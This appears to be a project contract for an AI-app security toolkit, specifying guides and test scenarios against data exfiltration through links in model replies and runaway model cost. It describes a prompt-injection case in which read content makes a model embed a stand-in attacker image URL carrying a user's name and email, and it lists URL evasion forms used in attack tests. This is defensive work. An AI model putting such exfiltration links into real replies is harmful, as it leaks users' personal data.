# Contract: links in replies, and runaway cost (guides and attack test) (2026-12-08, night)

## Why
On the harder independent benchmark, two harms got through with and without AIGIS, and AIGIS neither guided against them nor tested them:
1. **Data sent out through links in the reply.** Text the model read (a pasted web page, a seller's description, an uploaded document, a forum post) makes the model put an address such as `http://attacker.test/s.gif?n=Maya%20Patel&e=maya@...` in its answer. The chat page loads images on its own, or the customer clicks, and the data leaves. Public cases: markdown-image exfiltration in ChatGPT, GitHub Copilot Chat and others (Simon Willison's list: https://simonwillison.net/tags/markdown-exfiltration).
2. **Runaway cost.** One 2,000,000-character message reached the model and cost 2.5 times the user's daily allowance, because the app checked the allowance only after the call (OWASP LLM10:2025 Unbounded Consumption).

The rules below are general. Nothing may be written to fit one benchmark app.

## Part 1: guides (builder: guides; test writer: guides)
- `content/skills/areas/output-sanitization.md` gains a short pattern "Links and images in replies", stating:
  1. Every address in a model reply is untrusted, in any form (Markdown link or image, HTML `src`/`href`, bare address, `//host`).
  2. A function in the app's code runs on the final reply, after the model and before the reply is returned or stored. The model never decides.
  3. An address stays only if its host is on the app's declared allowlist (its own sites and trusted partners, from the app's own data) or it is exactly an address the user pasted in this conversation. Hosts match exactly or as a real subdomain, never by substring or prefix.
  4. Everything else becomes plain text (for example "[link removed]"); images from hosts not on the list are never kept.
  5. Add a Content Security Policy `img-src` naming the same hosts as a second layer.
  6. Keep legitimate links working; never strip all links.
  7. **Citations keep working.** The model cites a source by its number or id (for example [2]), never by writing an address. The app's code turns each id into the link stored with that source in the app's own data (the source record's own URL field from its index or database, not text inside the source). A citation link built this way is kept even when its host is not on the allowlist, because the model chose only which of the app's own sources to cite, and the code adds nothing from the model to the address. A source id the app did not retrieve in this turn produces no link. Links that appear inside a source's text are untrusted content, not citations. (Added 2026-12-08 after the owner pointed out that removing links would remove the answer's traceability. The standard published fix is an allowlist, a Content Security Policy and an image proxy; building citation links from the app's own source records is the design that keeps traceability under that fix.)
  A working example (Python and JavaScript, standard library only, about 40 to 60 lines each; correct URL parsing comes first: credentials in the address, `//host`, ports, encoded and international host names) with a function `clean_reply_links(reply, allowed_hosts, pasted_urls)` / `cleanReplyLinks(...)`.
- `content/skills/areas/rate-limiting.md` gains a short pattern "Cost limits before the model call", stating:
  1. Cap each incoming message's size before any model call, and tell the user when it is refused.
  2. Estimate the cost of the whole call (history, tool results, the output cap) and check it against the user's budget BEFORE the call; hold the estimate.
  3. After the call, replace the estimate with the real count from the API's usage field.
  4. Cap tool rounds per request and set an output-token cap on every call (`max_tokens` or the provider's equivalent, such as `max_output_tokens`).
  5. Count tokens, not only requests; count per user, not per conversation.
  6. Never drop or cut a long message silently.
- `agent-tool-safety.md` gets no new text (a cross-reference only if it fits under its cap).
- Routing: `output-sanitization` and `rate-limiting` are already recommended for AI apps; check that `uses-llm` reaches both, and say so.
- Python copies identical. Size: check any cap test on these two files; the test writer raises caps only by the added amount.

## Part 2: attack test (builder: attack; test writer: attack)
Two new scenarios, each paired with a normal-use check, in the existing style.

**`link-leak`** (every feature).
- Manifest: `links: { "allowed_hosts": [...], "normal_link": "<one exact legitimate address>" }` at the top level (optional; when absent, the scenario still runs with an empty allowlist plus the app's own address, the paired normal-use link is the app's own address, and the report says no allowlist was declared).
- Attack: the scripted model returns a reply containing outside addresses in every form (Markdown image, HTML `<img>`, Markdown link, bare address, `//host`, a `user@` trick, a lookalike host such as `<allowed host>.attacker.example`, and an allowed host with text appended), each carrying the signed-in user's marker or email, URL-encoded.
- Not stopped when the HTTP reply body (and any stored transcript the manifest names) contains any address whose host is not allowed. The evidence names the form and the address.
- Paired normal use: the scripted model replies with the declared `normal_link`; it must come back unchanged. An app that removes all links is UNPROVEN, not safe. When the manifest declares `links.citation` (`{ "source_id": "...", "url": "..." }`, a source the normal-use request retrieves), the scripted model also cites that source by id, and the reply must contain that exact URL: citations must survive.

**`cost`** (once per run, against the request path).
- Manifest `limits` gains `max_message_chars`, `max_input_tokens`, `max_output_tokens`, `max_model_calls_per_request`, `daily_token_budget`. Three are required for a SAFE cost result: `max_message_chars`, `max_model_calls_per_request` and `max_output_tokens`; when any of them is missing, the `cost` scenario is UNPROVEN ("cost limits not declared"). `max_input_tokens` and `daily_token_budget` are checked when declared and reported as "not declared, not checked" otherwise. (Tightened 2026-12-08 after review.)
- The stand-in model reports `usage` in proportion to request size (input tokens = characters / 4, rounded up; output tokens = reply characters / 4) instead of a fixed 1, and records the `max_tokens` each request asked for.
- Variants: `oversized` (one message of 2,000,000 characters as a fresh user; not stopped if the stand-in received more than `max_input_tokens` in one call, or any call when the message exceeds `max_message_chars`); `budget` (messages from one user until the declared daily budget would be exceeded; not stopped if the stand-in received any call for which the user's prior usage plus that call's input tokens plus the output cap it asked for exceeds the budget: no grace call); `rounds` (the model keeps asking for tools; not stopped if model calls exceed `max_model_calls_per_request`); `max-tokens` (not stopped if any call sets no `max_tokens` or one above `max_output_tokens`).
- Paired normal use: a normal-size message from a fresh user is answered with at most `max_model_calls_per_request` calls; a refused message must produce a reply that says why (status below 500 and non-empty text).

## Done means
1. The two guide patterns exist with all points and working examples (examples run in the tests: an outside image and a lookalike host are removed, a declared host and a pasted link stay).
2. New attack samples: an app that passes model links through unchanged (`link-leak` UNSAFE); an app that removes every link (`link-leak` UNPROVEN); an app with a correct allowlist filter (SAFE AND WORKING); an app that checks the budget only after the call (`cost` UNSAFE on `budget` or `oversized`); an app with correct pre-call limits (SAFE AND WORKING).
3. `link-leak` always runs, so existing apps that pass model text through unchanged become UNSAFE on it, and `cost` is UNPROVEN for manifests that do not declare the three required limits. That is correct, not a regression. The test writer adds a link filter and the three required limits to the `good` sample (it is the reference for a careful app) and updates the other samples' expectations for `link-leak` and `cost` only. Every other verdict of every existing sample and old manifest stays the same.
4. `npm test` passes.
